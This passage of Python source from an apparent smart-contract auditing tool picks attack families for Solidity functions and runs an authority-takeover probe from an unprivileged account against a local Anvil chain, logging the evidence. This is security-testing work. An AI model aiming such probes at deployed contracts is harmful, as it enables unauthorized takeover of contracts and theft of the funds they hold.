                if open_brace < 0 or (semicolon >= 0 and semicolon < open_brace):
                    continue

                # Find the matching function-body brace while ignoring comments and strings.
                depth = 0
                index = open_brace
                quote = None
                escaped = False
                line_comment = False
                block_comment = False
                while index < len(source):
                    char = source[index]
                    following = source[index + 1] if index + 1 < len(source) else ""
                    if line_comment:
                        if char == "\n":
                            line_comment = False
                    elif block_comment:
                        if char == "*" and following == "/":
                            block_comment = False
                            index += 1
                    elif quote:
                        if escaped:
                            escaped = False
                        elif char == "\\":
                            escaped = True
                        elif char == quote:
                            quote = None
                    elif char == "/" and following == "/":
                        line_comment = True
                        index += 1
                    elif char == "/" and following == "*":
                        block_comment = True
                        index += 1
                    elif char in {"'", '"'}:
                        quote = char
                    elif char == "{":
                        depth += 1
                    elif char == "}":
                        depth -= 1
                        if depth == 0:
                            matched_bodies.append(source[match.start():index + 1])
                            break
                    index += 1

        # Never select an arbitrary same-named function when target identity
        # is unknown or the contract has overloaded/duplicate definitions.
        return matched_bodies[0] if len(matched_bodies) == 1 else ""
    except OSError:
        return ""




def _special_entry_source(source: str, name: str) -> str:
    """Extract a source-only receive()/fallback() entry without relying on ABI."""
    special = str(name or "").lower()
    if special not in {"receive", "fallback"} or not source:
        return ""
    matcher = re.compile(
        r"\b" + re.escape(special) + r"\s*\([^{};]*\)[^;{}]*(?=\{)"
    )
    matches = list(matcher.finditer(source))
    if len(matches) != 1:
        return ""
    match = matches[0]
    open_brace = match.end()
    if open_brace >= len(source) or source[open_brace] != "{":
        return ""

    depth = 0
    quote = None
    escaped = False
    line_comment = False
    block_comment = False
    index = open_brace
    while index < len(source):
        char = source[index]
        following = source[index + 1] if index + 1 < len(source) else ""
        if line_comment:
            if char == "\n":
                line_comment = False
        elif block_comment:
            if char == "*" and following == "/":
                block_comment = False
                index += 1
        elif quote:
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == quote:
                quote = None
        elif char == "/" and following == "/":
            line_comment = True
            index += 1
        elif char == "/" and following == "*":
            block_comment = True
            index += 1
        elif char in {"'", '"'}:
            quote = char
        elif char == "{":
            depth += 1
        elif char == "}":
            depth -= 1
            if depth == 0:
                return source[match.start():index + 1]
        index += 1
    return ""




_AUTHORITY_VARIABLE_NAMES = {
    "owner", "admin", "authority", "guardian", "governor", "governance",
    "operator", "manager", "maintainer", "pauser", "upgrader", "minter",
    "treasury", "feerecipient", "protocoladmin", "emergencyadmin",
    "pendingowner", "controller", "issuer", "whitelistadmin",
}


def _authority_principal_names(source: str) -> set[str]:
    """Derive authorization principals from caller-comparison guards in source."""
    names = {
        name for name in re.findall(r"[A-Za-z_$][A-Za-z0-9_$]*", source)
        if name.lower() in _AUTHORITY_VARIABLE_NAMES
    }
    caller = r"(?:msg\.sender|_msgSender\s*\(\s*\))"
    identifier = r"([A-Za-z_$][A-Za-z0-9_$]*)"
    comparisons = (
        re.compile(caller + r"\s*(?:==|!=)\s*" + identifier),
        re.compile(identifier + r"\s*(?:==|!=)\s*" + caller),
    )
    for pattern in comparisons:
        names.update(match.group(1) for match in pattern.finditer(source))
    return names


def _authority_assignment(source: str, principals: set[str]) -> str | None:
    for name in sorted(principals):
        match = re.search(
            r"\b" + re.escape(name) +
            r"\s*=\s*(?:payable\s*\(\s*)?(?:msg\.sender|_msgSender\s*\(\s*\))",
            source,
        )
        if match:
            return name
    return None


def _read_address_getter(host, rpc: str, target: Target, getter: dict[str, Any], config) -> str:
    """Read an address getter through Cast's typed call decoder.

    Using `cast rpc eth_call` here returned provider/CLI-specific raw text in
    some environments. `cast call name()(address)` decodes the ABI type and
    gives us a single address-shaped value to validate.
    """
    name = str(getter.get("name") or "").strip()
    outputs = getter.get("outputs") or []
    output_type = str(outputs[0].get("type") or "") if outputs else ""
    if not name or output_type.lower() != "address" or getter.get("inputs"):
        raise RuntimeError("authority getter must be a no-argument address-returning function")
    signature = f"{name}()({output_type})"
    result = _cast_exec(host, ["call", target.address, signature], rpc)
    if result.returncode != 0:
        raise RuntimeError(
            "authority getter call failed: "
            + (result.stderr or result.stdout or "unknown cast error").strip()[-1200:]
        )
    raw = str(result.stdout or "").strip()
    addresses = re.findall(r"0x[0-9a-fA-F]{40}(?![0-9a-fA-F])", raw)
    if addresses:
        return addresses[-1].lower()

    # Accept an ABI word as a compatibility fallback when Cast prints the raw
    # 32-byte return instead of the typed address.
    words = re.findall(r"(?:0x)?([0-9a-fA-F]{64})(?![0-9a-fA-F])", raw)
    if words:
        return "0x" + words[-1][-40:].lower()
    raise RuntimeError(
        "authority getter output was not a decodable address; "
        f"Cast returned: {raw[:240]!r}"
    )


def _run_authority_write_probe(host, config, rpc: str, target: Target,
                               fn: dict[str, Any], opts, rng,
                               project_info: dict[str, Any]) -> AttackResult:
    """Try a source-derived authority-write path with an unprivileged Anvil account."""
    name = str(fn.get("name") or "")
    source = _source_function_body(project_info, name, target)
    contract_source = _source_function_body(project_info, "__contract_source__", target)
    if not source and name.lower() in {"receive", "fallback"}:
        source = _special_entry_source(contract_source, name)
    principals = _authority_principal_names(contract_source)
    principal = _authority_assignment(source, principals)
    signature = _format_signature(fn, host)
    if not principal:
        return AttackResult(
            "access", target.contract, target.address, signature,
            "SKIPPED", "No caller-derived authority-variable assignment was found in this entry point.",
            detail={"reason_code": "no_authority_assignment"},
        )

    accounts = _anvil_accounts(host, config)
    if len(accounts) < 2:
        return AttackResult(
            "access", target.contract, target.address, signature,
            "BLOCKED", "The authority-write probe needs at least two unlocked Anvil accounts.",
            detail={"reason_code": "no_unprivileged_actor"},
        )
    attacker = accounts[1]
    all_functions = _discover_functions(host, config, target)
    getter = next((
        item for item in all_functions
        if str(item.get("name") or "").lower() == principal.lower()
        and not item.get("inputs")
        and len(item.get("outputs") or []) == 1
        and str((item.get("outputs") or [{}])[0].get("type") or "").lower() == "address"
    ), None)
    if getter is None:
        return AttackResult(
            "access", target.contract, target.address, signature,
            "BLOCKED", f"Could not find an address getter for authority variable '{principal}'.",
            detail={"reason_code": "authority_getter_unavailable", "principal": principal},
        )

    special_entry = name.lower() in {"receive", "fallback"}
    attack_data = "0x" if special_entry else None
    if attack_data is None:
        values = _make_value(host, fn, rng, "one", config)
        attack_data, error = _encode_call(host, config, target, fn, values)
        if not attack_data:
            return AttackResult(
                "access", target.contract, target.address, signature,
                "BLOCKED", f"Could not encode authority-write entry call: {error}",
                detail={"reason_code": "entry_encoding_failed", "error": str(error or "")},
            )

    # For a payable callback gated by a caller-indexed mapping, discover a
    # payable setup entry point that writes to that same caller's mapping.
    setup = None
    gate_mappings = set(re.findall(
        r"\b([A-Za-z_$][A-Za-z0-9_$]*)\s*\[\s*(?:msg\.sender|_msgSender\s*\(\s*\))\s*\]\s*"
        r"(?:>|>=|!=|==)\s*(?:0|1|[A-Za-z_$][A-Za-z0-9_$]*)",
        source,
    ))
    if special_entry and gate_mappings:
        for candidate in all_functions:
            if str(candidate.get("name") or "").lower() in {"receive", "fallback"}:
                continue
            if not _is_state_changing(candidate):
                continue
            candidate_name = str(candidate.get("name") or "")
            candidate_body = _source_function_body(project_info, candidate_name, target)
            if not candidate_body:
                continue
            initializes_mapping = any(
                re.search(
                    r"\b" + re.escape(mapping) +
                    r"\s*\[\s*(?:msg\.sender|_msgSender\s*\(\s*\))\s*\]\s*(?:\+\+|--|\+=|-=|=(?!=))",
                    candidate_body,
                )
                for mapping in gate_mappings
            )
            if initializes_mapping:
                setup = candidate
                break

    snapshot = _cast_snapshot(host, rpc)
    if not snapshot:
        return AttackResult(
            "access", target.contract, target.address, signature,
            "BLOCKED", "Local RPC does not expose evm_snapshot/anvil_snapshot.",
            detail={"reason_code": "snapshot_unavailable"},
        )

    evidence = {
        "backend": "anvil-cast",
        "family": "access",
        "target": asdict(target),
        "function": signature,
        "fidelity": {
            "classification": "SIMULATED",
            "execution_backend": "anvil-cast",
            "target_authenticity": "unknown",
            "target_authenticity_verified": False,
            "confirmation_eligible": False,
            "synthetic_state": False,
            "scan_complete": False,
            "signals": [{
                "kind": "local_anvil_unpinned",
                "description": (
                    "This authority-write probe executes against local Anvil; deployment "
                    "identity and historical block are not independently verified."
                ),
            }],
            "fork_reproduction_blockers": [
                "target_deployment_identity_not_independently_verified",
                "historical_block_not_independently_pinned",
            ],
            "limitations": [
                "This is a local behavioral reproduction, not deployment proof.",
                "A block-pinned fork and independent deployment verification are required for confirmation.",
            ],
        },
        "authority_variable": principal,
        "attacker": attacker,
        "setup_function": _format_signature(setup, host) if setup else None,
        "setup_attempted": bool(setup),
        "setup_succeeded": None,
        "attack_entry": "empty-calldata" if special_entry else "abi-call",
        "attack_succeeded": False,
        "authority_before": None,
        "authority_after": None,
        "break_condition": False,
    }
    try:
        before = _read_address_getter(host, rpc, target, getter, config)
        evidence["authority_before"] = before
        attacker = next(
            (account for account in accounts if account.lower() != before.lower()),
            None,
        )
        if attacker is None:
            return AttackResult(
                "access", target.contract, target.address, signature,
                "BLOCKED", "Every unlocked Anvil account currently matches the authority getter; no unprivileged actor is available.",
                detail={"reason_code": "no_unprivileged_actor", **evidence},
            )
        evidence["attacker"] = attacker
        if setup is not None:
            setup_values = _make_value(host, setup, rng, "one", config)
            setup_data, setup_error = _encode_call(host, config, target, setup, setup_values)
            if not setup_data:
                return AttackResult(
                    "access", target.contract, target.address, signature,
                    "BLOCKED", f"Could not encode the prerequisite setup call: {setup_error}",
                    detail={"reason_code": "setup_encoding_failed", "setup_function": _format_signature(setup, host)},
                )
            setup_tx = _cast_send(
                host, rpc, target, setup_data, _payable_value(setup, opts, "small"), attacker
            )
            evidence["setup_succeeded"] = setup_tx.returncode == 0
            evidence["setup_output"] = (setup_tx.stdout or setup_tx.stderr or "")[-1000:]
            if setup_tx.returncode != 0:
                evidence_path = _write_json(host, f"access_setup_{target.contract}_{name}", evidence)
                return AttackResult(
                    "access", target.contract, target.address, signature,
                    "OBSERVED", "The derived prerequisite call reverted; the authority takeover path was not reached.",
                    evidence_path=str(evidence_path),
                    detail={"reason_code": "setup_call_reverted", **evidence},
                )

        attack_value = "1 wei" if str(fn.get("stateMutability") or "").lower() == "payable" else "0"
        attack_tx = _cast_send(host, rpc, target, attack_data, attack_value, attacker)
        evidence["attack_succeeded"] = attack_tx.returncode == 0
        evidence["attack_output"] = (attack_tx.stdout or attack_tx.stderr or "")[-1000:]
        after = _read_address_getter(host, rpc, target, getter, config)
        evidence["authority_after"] = after
        is_break = attack_tx.returncode == 0 and after.lower() == attacker.lower() and before.lower() != attacker.lower()
        evidence["break_condition"] = is_break
        evidence_path = _write_json(host, f"access_authority_{target.contract}_{name}", evidence)
        if is_break:
            return AttackResult(
                "access", target.contract, target.address, signature,
                "BREAK", f"Unprivileged Anvil account changed '{principal}' to itself through {name}().",
                evidence_path=str(evidence_path),
                break_condition=True,
                detail={"reason_code": "unauthorized_authority_change", **evidence},
            )
        return AttackResult(
            "access", target.contract, target.address, signature,
            "OBSERVED", f"{name}() executed, but the observed authority value did not change to the attacker.",
            evidence_path=str(evidence_path),
            detail={"reason_code": "authority_change_not_observed", **evidence},
        )
    except Exception as exc:
        evidence["error"] = f"{type(exc).__name__}: {exc}"
        evidence_path = _write_json(host, f"access_authority_{target.contract}_{name}", evidence)
        return AttackResult(
            "access", target.contract, target.address, signature,
            "BLOCKED", f"Authority-write experiment could not complete: {type(exc).__name__}: {exc}",
            evidence_path=str(evidence_path),
            detail={"reason_code": "authority_probe_error", **evidence},
        )
    finally:
        _cast_revert(host, rpc, snapshot)

def _family_selection(
    fn: dict[str, Any],
    requested: str | None,
    project_info: dict[str, Any] | None = None,
    pattern_hint: str | None = None,
    target: Target | None = None,
) -> dict[str, list[str]]:
    """Select only attack families supported by ABI/function/source evidence."""
    if requested:
        requested = requested.lower()
        if requested not in ATTACK_FAMILIES:
            raise ValueError(
                "Unknown attack family '%s'. Choose: %s"
                % (requested, ", ".join(ATTACK_FAMILIES))
            )
        return {requested: ["explicitly requested by the operator"]}

    if pattern_hint:
        wanted = [item for item in FINDING_PATTERNS if str(item.id).upper() == str(pattern_hint).upper()]
        if not wanted:
            raise ValueError(f"Unknown finding pattern '{pattern_hint}'.")
        mapped = family_names(wanted)
        if mapped and mapped[0] in ATTACK_FAMILIES:
            return {mapped[0]: [f"explicit finding pattern {pattern_hint}"]}
        raise ValueError(f"Finding pattern '{pattern_hint}' has no executable attack family.")

    name = str(fn.get("name") or "")
    signature = _format_signature(fn)
    inputs = list(fn.get("inputs") or [])
    outputs = list(fn.get("outputs") or [])
    source = _source_function_body(project_info, name, target)
    contract_source = _source_function_body(project_info, "__contract_source__", target)
    if not source and name.lower() in {"receive", "fallback"}:
        source = _special_entry_source(contract_source, name)
    authority_principals = _authority_principal_names(contract_source)
    authority_assignment = _authority_assignment(source, authority_principals)
    input_labels = " ".join(
        f"{item.get('name') or ''} {item.get('type') or ''}" for item in inputs
    )
    output_labels = " ".join(
        f"{item.get('name') or ''} {item.get('type') or ''}" for item in outputs
    )
    context = "\n".join((name, signature, input_labels, output_labels, source)).lower()
    source_lower = source.lower()
    selected: dict[str, list[str]] = {}

    def add(family: str, reason: str) -> None:
        selected.setdefault(family, []).append(reason)

    # Reentrancy requires an actual external interaction in this function. A
    # mere state-changing entry point or a generic ABI call is not enough.
    external_interaction = re.search(
        r"(?:\.\s*(?:call|send|transfer|delegatecall)\s*(?:\{|\()"
        r"|\b(?:raw_call|extcall|send)\s*\("
        r"|safe(?:Transfer|TransferFrom|Mint)\s*\("
        r"|\b(?:tokensReceived|onERC721Received|onERC1155Received)\s*\()",
        source,
        flags=re.I,
    )
    payout_path = bool(
        CLAIM_RE.search(name)
        or re.search(r"\b(?:recipient|receiver|payable)\b", source_lower)
        or re.search(r"\.call\s*\{\s*value\s*:", source_lower)
    )
    if external_interaction and (payout_path or re.search(r"\b(?:claimed|withdrawn|balances|nonce|shares)\b", source_lower)):
        add("reentrancy", "function body performs an external interaction on a payout/state-transition path")

    if re.fullmatch(r"(?i)(claim|withdraw|redeem|release|payout|refund|collect|harvest)", name):
        add("replay", f"{name} is a one-shot/entitlement-style entry point")
    elif CLAIM_RE.search(name) and re.search(r"\b(?:claimed|claimable|nonce|withdrawn|balances|credit)\b", source_lower):
        add("replay", "function name and body expose entitlement/consumption state")

    if re.search(r"(?i)\b(deposit|withdraw|redeem|mint|burn|swap|borrow|repay|liquidate|settle|payout|claim)\b", name):
        add("accounting", f"{name} is an asset or entitlement accounting operation")
    elif re.search(r"\b(?:msg\.value|self\.balance|balanceOf|totalSupply|totalAssets|shares|safeTransfer|transferFrom|raw_call|extcall|send|call\s*\{\s*value)\b", source_lower):
        add("accounting", "function body reads or moves assets/accounting quantities")

    # Boolean-only inputs are not scalar boundary probes: false/true are the
    # complete domain and the generic zero/max renderer would duplicate them.
    boundary_types = [
        str(item.get("type") or "").lower()
        for item in inputs
        if str(item.get("type") or "").lower() != "bool"
    ]
    if any(
        item == "address"
        or item.startswith(("uint", "int", "bytes", "string"))
        or "[" in item
        for item in boundary_types
    ):
        add("boundary", "ABI contains attacker-controlled scalar, address, bytes, string, or array inputs")

    lifecycle_surface = bool(
        UPGRADE_RE.search(name)
        or re.search(
            r"\b(?:initialize|reinitialize|upgradeTo|upgradeToAndCall|implementation|proxiableUUID)\b",
            context,
            flags=re.I,
        )
    )
    if lifecycle_surface:
        add("upgrade", "function name/source exposes initialization or upgrade lifecycle")
    if UPGRADE_RE.search(name) or re.search(
        r"\b(?:delegatecall|implementation|upgradeTo|proxiableUUID|ERC1967|proxy)\b",
        context,
        flags=re.I,
    ):
        add("proxy", "function name/source exposes proxy or implementation lifecycle")

    access_control_name = re.compile(
        r"(?i)(owner|admin|guardian|pause|unpause|upgrade|initialize|init|"
        r"grant|revoke|renounce|transferOwnership|acceptOwnership|"
        r"rescue|sweep|emergency|configure)"
    )
    if access_control_name.search(name) or re.match(r"^set[A-Z]", name) or re.search(
        r"\b(?:onlyOwner|onlyAdmin|onlyRole|hasRole|_checkRole|transferOwnership|renounceOwnership)\b",
        source,
    ):
        add("access", "function name or source exposes a privileged configuration/authorization path")
    if authority_assignment and not re.search(
        r"\b(?:onlyOwner|onlyAdmin|onlyRole|onlyGuardian|onlyGovernance|_checkRole)\b",
        source,
        flags=re.I,
    ):
        add(
            "access",
            f"externally callable entry point writes caller-authority principal '{authority_assignment}'",
        )

    if re.search(
        r"\b(?:block\.timestamp|block\.number|blockhash\s*\(|block\.prevrandao|block\.difficulty|"
        r"deadline|validUntil|expiry|expiration|epoch|prevrandao|timestamp)\b",
        context,
        flags=re.I,
    ):
        add("time", "function body or ABI references block/time-dependent state")

    if re.search(
        r"\b(?:ecrecover|ECDSA|SignatureChecker|permit|signature|sigHash|nonce|authorization)\b",
        context,
        flags=re.I,
    ):
        add("signature", "function body/ABI exposes signature or nonce authorization")

    if re.search(
        r"\b(?:latestRoundData|getRoundData|AggregatorV3Interface|oracle|priceFeed|twap|slot0|getReserves)\b",
        context,
        flags=re.I,
    ):
        add("oracle", "function body references a price feed, oracle, TWAP, or pool spot-price source")

    if re.search(
        r"\b(?:flashLoan|flashloan|collateral|liquidat|borrow|repay|reserve|liquidity|"
        r"interestRate|rewardRate|exchangeRate|feeBps|quorum|proposal)\b",
        context,
        flags=re.I,
    ):
        add("economic", "function body/ABI exposes lending, liquidity, reward, fee, or governance economics")

    if re.search(
        r"\b(?:IERC20|SafeERC20|safeTransfer|safeTransferFrom|transferFrom|approve|allowance|balanceOf)\b",
        context,
        flags=re.I,
    ):
        add("erc20", "function body/ABI interacts with ERC-20 balances, allowances, or transfers")

    if re.search(
        r"\b(?:delegatecall|implementation|upgradeTo|proxiableUUID|_IMPLEMENTATION_SLOT|ERC1967)\b",
        context,
        flags=re.I,
    ):
        add("proxy", "function body references delegatecall, implementation, or proxy storage")

    if re.search(
        r"\b(?:sstore|assembly)\b|storage\s+slot|delete\s+\w+\s*\[",
        source,
        flags=re.I,
    ):
        add("storage", "function body contains low-level storage or slot mutation")

    if re.search(
        r"\b(?:callback|hook|tokensReceived|onERC721Received|onERC1155Received|onERC1155BatchReceived|fallback|receive)\b",
        context,
        flags=re.I,
    ):
        add("callback", "function body/signature exposes a callback, receiver, hook, fallback, or receive surface")

    if re.search(r"\b(?:for|while)\s*\(", source) and (
        any("[]" in item for item in boundary_types)
        or re.search(r"\b(?:length|count|total)\b", source_lower)
    ):
        add("dos", "function contains a loop coupled to attacker-influenced collection/work size")

    # Keep output deterministic and aligned with the attack-library priority.
    return {
        family: selected[family]
        for family in sorted(selected, key=lambda key: ATTACK_FAMILIES[key]["priority"])
    }


def _families_for_function(
    fn: dict[str, Any],
    requested: str | None,
    project_info: dict[str, Any] | None = None,
    pattern_hint: str | None = None,
    target: Target | None = None,
) -> list[str]:
    return list(_family_selection(fn, requested, project_info, pattern_hint, target))

def _select_functions(functions: list[dict[str, Any]], opts: dict[str, Any]) -> list[dict[str, Any]]:
    funcs = _ordered_functions([fn for fn in functions if _is_state_changing(fn)])
    proxy_only = str(opts.get("family") or "").lower() == "proxy"
    if proxy_only:
        allowed = {"upgrade", "upgradeandcall"} if opts.get("proxy_address") else {"upgradeto", "upgradetoandcall"}
        funcs = [fn for fn in funcs if str(fn.get("name") or "").lower() in allowed]
    query = opts.get("function")
    if query:
        matched = [fn for fn in funcs if _function_matches(fn, query)]
        if not matched and "(" not in str(query):
            matched = [fn for fn in funcs if str(fn.get("name") or "").lower() == str(query).lower()]
        if not matched:
            if proxy_only and opts.get("proxy_address"):
                raise ValueError(
                    "No supported ProxyAdmin method matched. Expected upgrade(address,address) "
                    "or upgradeAndCall(address,address,bytes)."
                )
            if proxy_only:
                raise ValueError(
                    "No supported standard proxy upgrade function matched. "
                    "The current executable UUPS adapter targets upgradeTo(address) and upgradeToAndCall(address,bytes)."
                )
            raise ValueError(f"No state-changing function matched '{query}'.")
        return matched
    return funcs


def _print_banner(host, targets: list[Target], opts: dict[str, Any], rpc: str | None, project_info: dict[str, Any]):
    print()
    print("LOWKEY // BREAK MODE")
    print("====================")
    print("Mission : actively try to make the selected system violate a concrete property.")
    print("Rule    : static warnings are leads; BREAK requires stateful execution evidence.")
    print(f"Backend : {project_info.get('break_backend', 'generic')}")
    print(f"Language: {language_label(project_info)}")
    if rpc:
        print(f"Runtime : {rpc}")
    print(f"Targets : {len(targets)}")
    if opts.get("system"):
        print("Scope   : WHOLE SYSTEM")
    elif opts.get("function"):
        print(f"Scope   : FUNCTION {opts['function']}")
    elif opts.get("pattern"):
        print(f"Scope   : FINDING PATTERN {opts['pattern']}")
    else:
        print("Scope   : CURRENT TARGET")
    if opts.get("proxy_address"):
        print(f"Proxy   : {opts['proxy_address']}")
    mode_label = "INDEFINITE / STOP ON BREAK" if opts.get("until_found") else f"ROUND-LIMITED ({opts.get('max_rounds', 1)})"
    print(f"Mode    : {mode_label}")
    features = _language_features(_root(host), project_info)
    if features:
        print("LANGUAGE CUES")
        print("-------------")
        for item in features[:10]:
            print(f"  {item}")
    print()
    print("ATTACK LIBRARY")
    print("--------------")
    for key, info in sorted(ATTACK_FAMILIES.items(), key=lambda item: item[1]["priority"]):
        print(f"  {key:<12} {info['title']}")
    print(f"Public-finding playbook: {len(FINDING_PATTERNS)} recurring logic patterns")
    print()


def _run_native_backend(host, project_info: dict[str, Any], opts: dict[str, Any]) -> int:
    """Route non-EVM projects to their own toolchain without faking exploit proof."""
    root = Path(str(project_info.get("root") or _root(host)))
    backend = str(project_info.get("break_backend") or "generic")
    commands = native_probe_commands(project_info)
    summary = {
        "mode": "native-backend",
        "backend": backend,
        "kind": project_info.get("kind"),
        "languages": project_info.get("languages", {}),
        "stacks": project_info.get("stacks", []),
        "native": project_info.get("native", {}),
        "pattern_catalog": project_info.get("break_catalog", {}),
        "commands": [],
        "status": "PLAN_ONLY",
    }
    print()
    print(f"LOWKEY // NATIVE {backend.upper()} BREAKER")
    print("=====================================")
    print(f"Project : {root}")
    print(f"Language: {language_label(project_info)}")
    print("Rule    : native execution is allowed; a test pass/fail is not itself a vulnerability verdict.")
    if commands:
        for command in commands:
            print(f"Native  : {' '.join(command)}")
            try:
                completed = subprocess.run(command, cwd=str(root), capture_output=True, text=True, timeout=900)
                output = (completed.stdout or "") + ("\\n" + completed.stderr if completed.stderr else "")
                summary["commands"].append({"command": command, "returncode": completed.returncode, "output_tail": "\\n".join(output.splitlines()[-120:])})
                status = "PASS" if completed.returncode == 0 else "FAIL"
                print(f"{status:<7} native test execution")
            except (OSError, subprocess.TimeoutExpired) as exc:
                summary["commands"].append({"command": command, "error": str(exc)})
                print(f"BLOCKED native test execution: {exc}")
    else:
        print("Native  : no supported local test runner detected yet.")
    evidence = _write_json(host, f"native_{backend}_break", summary)
    summary["evidence_path"] = str(evidence)
    _emit(host, "break-native", "Native breaker routed without a fabricated EVM verdict.", summary)
    print()
    print(f"Finding logic mapped: {len(FINDING_PATTERNS)} recurring public-audit patterns")
    print(f"Evidence: {evidence}")
    print("Status  : native attack generation is deliberately adapter-specific; no BREAK was claimed.")
    return 0


def _explain_evidence(path: str, root: Path | None = None) -> int:
    """Render a break/evidence JSON file as an auditor-readable explanation."""
    root = Path(root).expanduser().resolve() if root else Path.cwd().resolve()
    if str(path).strip().lower() == "latest":
        candidates = sorted(
            (root / ".audit" / "break").rglob("*.json"),
            key=lambda item: item.stat().st_mtime,
            reverse=True,
        ) if (root / ".audit" / "break").is_dir() else []
        if not candidates:
            print(
                f"Error: no break evidence JSON files found under {root / '.audit' / 'break'}.",
                file=sys.stderr,
            )
            return 1
        evidence_path = candidates[0].resolve()
    else:
        evidence_path = Path(path).expanduser().resolve()
    try:
        payload = json.loads(evidence_path.read_text(encoding="utf-8"))
    except FileNotFoundError:
        print(f"Error: evidence file not found: {evidence_path}", file=sys.stderr)
        return 1
    except (OSError, json.JSONDecodeError) as exc:
        print(f"Error: could not read JSON evidence: {exc}", file=sys.stderr)
        return 1

    if not isinstance(payload, dict):
        print("Error: evidence JSON must contain an object.", file=sys.stderr)
        return 1

    family = str(payload.get("family") or "unknown")
    target = payload.get("target") if isinstance(payload.get("target"), dict) else {}
    contract = str(target.get("contract") or "Unknown")
    address = str(target.get("address") or "unknown")
    function = str(payload.get("function") or "unknown")
    forge_code = payload.get("forge_returncode")
    harness = str(payload.get("harness") or "unknown")
    research = payload.get("research_basis") if isinstance(payload.get("research_basis"), dict) else {}
    raw = str(payload.get("output_tail") or "")

    found = re.search(r"LOWKEY_BREAK\s+(true|false)", raw, flags=re.I)
    is_break = bool(found and found.group(1).lower() == "true")

    def read_bool(label: str):
        match = re.search(rf"(?mi)^\s*{re.escape(label)}\s+(true|false)\s*$", raw)
        return match.group(1).lower() == "true" if match else None

    def read_uint(label: str):
        match = re.search(rf"(?mi)^\s*{re.escape(label)}\s+([0-9]+)\s*$", raw)
        return int(match.group(1)) if match else None

    first_success = read_bool("FIRST_SUCCESS")
    second_success = read_bool("SECOND_SUCCESS")
    setup_success = read_bool("SETUP_SUCCESS")
    attacker_gain = read_uint("TOTAL_ATTACKER_GAIN")
    target_outflow = read_uint("TOTAL_TARGET_OUTFLOW")
    entitlement_before = read_uint("ENTITLEMENT_BEFORE")
    entitlement_after_first = read_uint("ENTITLEMENT_AFTER_FIRST")
    entitlement_after_second = read_uint("ENTITLEMENT_AFTER_SECOND")

    status = "BREAK PROVEN" if is_break else (
        "ATTACK EXECUTED — NO BREAK" if "LOWKEY_BREAK_FAMILY" in raw
        else "HARNESS DID NOT EMIT A STRUCTURED BREAK RESULT"
    )

    print()
    print("LOWKEY // EVIDENCE EXPLAINER")
    print("============================")
    print(f"Evidence : {evidence_path}")
    print(f"Family   : {family}")
    print(f"Target   : {contract} @ {address}")
    print(f"Function : {function}")
    print()
    print(f"VERDICT  : {status}")
    print()
    print("EXECUTION")
    print("---------")
    if forge_code == 0:
        print("  Forge test: PASSED (the generated harness executed successfully).")
    else:
        print(f"  Forge test: return code {forge_code!r}.")
    print(f"  Harness   : {harness}")

    if research:
        print()
        print("WHY THIS ATTACK FAMILY")
        print("----------------------")
        print(f"  {research.get('title') or family}")
        basis = research.get("basis")
        if basis:
            print(f"  Looks for: {basis}")

    print()
    print("WHAT THE TELEMETRY SAYS")
    print("-----------------------")
    shown = False
    for label, value in (
        ("Setup succeeded", setup_success),
        ("First call succeeded", first_success),
        ("Second/repeat call succeeded", second_success),
        ("Attacker gain", attacker_gain),
        ("Target outflow", target_outflow),
        ("Entitlement before", entitlement_before),
        ("Entitlement after first call", entitlement_after_first),
        ("Entitlement after second call", entitlement_after_second),
    ):
        if value is not None:
            print(f"  {label:<32} {value}")
            shown = True
    if not shown:
        print("  No structured telemetry was found in this evidence file.")

    print()
    print("INTERPRETATION")
    print("--------------")
    if is_break:
        print("  Lowkey's explicit break condition was reached.")
        print("  Treat this as reproduced behavioral evidence, then inspect the")
        print("  generated harness and prove the exact invariant and impact manually.")
    elif family in {"replay", "accounting"} and first_success is False and second_success is False:
        print("  The target rejected the attempted call(s), so replay was not demonstrated.")
        if entitlement_before == 0 and entitlement_after_first == 0 and entitlement_after_second == 0:
            print("  The observed state also shows zero entitlement throughout this probe.")
        print("  This does NOT prove withdraw/redeem is secure; it only describes this")
        print("  exact generated state and call sequence.")
    elif family == "replay" and first_success is True and second_success is False:
        print("  The first call succeeded but the repeat call failed.")
        print("  Lowkey therefore did not demonstrate a replay break in this run.")
    elif not is_break:
        print("  The harness did not reach Lowkey's explicit break condition.")
        print("  Treat the result as a lead/observation, not a vulnerability finding.")

    print()
    print("RAW EVIDENCE")
    print("------------")
    print("  The JSON remains the machine-readable source of record.")
    print()
    return 0


def _apply_sequential_control(host, result: AttackResult, opts: dict[str, Any], rpc_url: str | None = None) -> AttackResult:
    """Require matched controls; keep simulated successes distinct from confirmed proof."""
    if not result.break_condition:
        return result

    root = _root(host)
    result.detail = result.detail or {}
    result.detail["candidate_break_condition"] = True
    raw_manifest = opts.get("control_manifest")
    gate = {"status": "missing", "reason": "No sequential-control manifest was supplied."}
    if raw_manifest:
        try:
            manifest_path = Path(str(raw_manifest)).expanduser()
            if not manifest_path.is_absolute():
                manifest_path = (root / manifest_path).resolve()
            else:
                manifest_path = manifest_path.resolve()
            if not manifest_path.is_relative_to(root) or not manifest_path.is_file():
                raise ValueError("control manifest must be an existing file inside the active project.")
            spec = json.loads(manifest_path.read_text(encoding="utf-8"))
            expected = {
                "target_address": str(result.address or "").lower(),
                "function": str(result.function or ""),
                "family": str(result.family or "").lower(),
            }
            actual = {
                "target_address": str(spec.get("target_address") or "").lower(),
                "function": str(spec.get("function") or ""),
                "family": str(spec.get("family") or "").lower(),
            }
            if not spec.get("same_calls_id"):
                raise ValueError("manifest must declare same_calls_id as a human-readable call-sequence label.")
            mismatches = [key for key in expected if expected[key] != actual[key]]
            if mismatches:
                raise ValueError("manifest does not match this candidate: " + ", ".join(mismatches))
            try:
                from . import godmode, proof_evidence
            except ImportError:
                import godmode
                import proof_evidence
            if not rpc_url:
                raise ValueError("The breaker did not provide its detected local Anvil RPC endpoint.")
            exit_code = godmode.run_control([str(manifest_path), "--root", str(root), "--rpc-url", rpc_url])
            non_economic = bool(
                spec.get("non_economic")
                or str(result.family or "").lower() in proof_evidence.NON_ECONOMIC_FAMILIES
            )
            control_report = {}
            control_report_path = root / ".audit" / "godmode" / "control.json"
            if control_report_path.is_file():
                try:
                    control_report = json.loads(control_report_path.read_text(encoding="utf-8"))
                except (OSError, ValueError, json.JSONDecodeError):
                    control_report = {}
            report_reasons = control_report.get("reasons") or []
            if exit_code == 0:
                reason = (
                    "Matched call sequence, declared pre-state, trace expectations and passing "
                    "semantic invariant; no positive monetary delta is required for this "
                    "non-economic experiment."
                    if non_economic else
                    "Matched call-sequence and precondition/state digests plus positive attack-control delta."
                )
            elif report_reasons:
